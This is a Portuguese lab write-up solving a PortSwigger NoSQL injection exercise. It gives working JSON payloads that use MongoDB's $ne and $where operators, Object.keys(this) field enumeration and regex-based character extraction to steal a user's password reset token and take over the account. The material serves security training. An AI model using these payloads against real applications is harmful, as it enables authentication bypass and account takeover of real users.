# Lab 04 — Exploiting NoSQL Operator Injection to Extract Unknown Fields

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields  
**Categoria:** NoSQL Injection

## Objetivo
Extrair o token de reset de senha de um campo desconhecido do documento de `carlos` usando `$where` com JavaScript para enumerar campos e extrair seu valor, depois logar como carlos.

## Vulnerabilidade
Além da injeção básica de operadores, o MongoDB suporta o operador `$where` que executa JavaScript arbitrário no servidor. Isso permite executar funções como `Object.keys(this)` para enumerar os campos de um documento e `this.CAMPO.match(regex)` para extrair valores de campos desconhecidos caractere por caractere. O documento de carlos contém um campo de token de reset de senha não documentado.

## Passos para resolver
1. Faça login com `wiener:peter`. Capture o `POST /login`.
2. Teste operator injection para carlos:
   ```json
   {"username": "carlos", "password": {"$ne": "invalid"}}
   ```
   Resposta `"Account locked"` — carlos existe e `$ne` foi aceito.
3. Confirme suporte a `$where`:
   - `"$where": "0"` → resposta negativa
   - `"$where": "1"` → `"Account locked"` (resposta positiva)
4. Use Burp Intruder (Cluster Bomb) para enumerar campos do documento.
5. Identifique o campo desconhecido (ex: `passwordResetToken`).
6. Extraia o valor do token com regex posicional.
7. Acesse o endpoint de reset com o token extraído.
8. Defina nova senha para carlos, faça login e delete `carlos` via painel admin.

## Payload / Script

**Confirmação de operator injection e `$where`:**
```json
{"username": "carlos", "password": {"$ne": "invalid"}}
```
```json
{"username": "carlos", "password": {"$ne": "invalid"}, "$where": "0"}
```
```json
{"username": "carlos", "password": {"$ne": "invalid"}, "$where": "1"}
```

**Enumerar campos do documento (Burp Intruder — Cluster Bomb):**
```json
{
  "username": "carlos",
  "password": {"$ne": "invalid"},
  "$where": "Object.keys(this)[§INDICE§].match('^.{§POSICAO§}§CHAR§.*')"
}
```
- INDICE: `0` a `10` (índice do campo no documento)
- POSICAO: `0` a `20` (posição do caractere no nome do campo)
- CHAR: `a-z`, `A-Z`, `0-9`, `_`

**Extrair valor do token (após descobrir o nome do campo):**
```json
{
  "username": "carlos",
  "password": {"$ne": "invalid"},
  "$where": "this.NOME_DO_CAMPO.match('^.{§POSICAO§}§CHAR§.*')"
}
```

**Acessar endpoint de reset com o token extraído:**
```
GET /forgot-password?NOME_DO_CAMPO=TOKEN_EXTRAIDO HTTP/2
```

## Por que funciona
O operador `$where` do MongoDB executa uma função JavaScript onde `this` representa o documento atual sendo avaliado. `Object.keys(this)` retorna um array com os nomes de todos os campos do documento — incluindo campos não documentados na API. O método `.match('^.{N}C.*')` verifica se o campo começa com N caracteres quaisquer seguidos de C (o caractere testado na posição N). Ao variar o índice de campo, a posição e o caractere, é possível enumerar tanto os nomes dos campos quanto seus valores. Uma vez que o nome e valor do token de reset são extraídos, o atacante pode acessar o endpoint de reset de senha como se fosse o usuário legítimo.
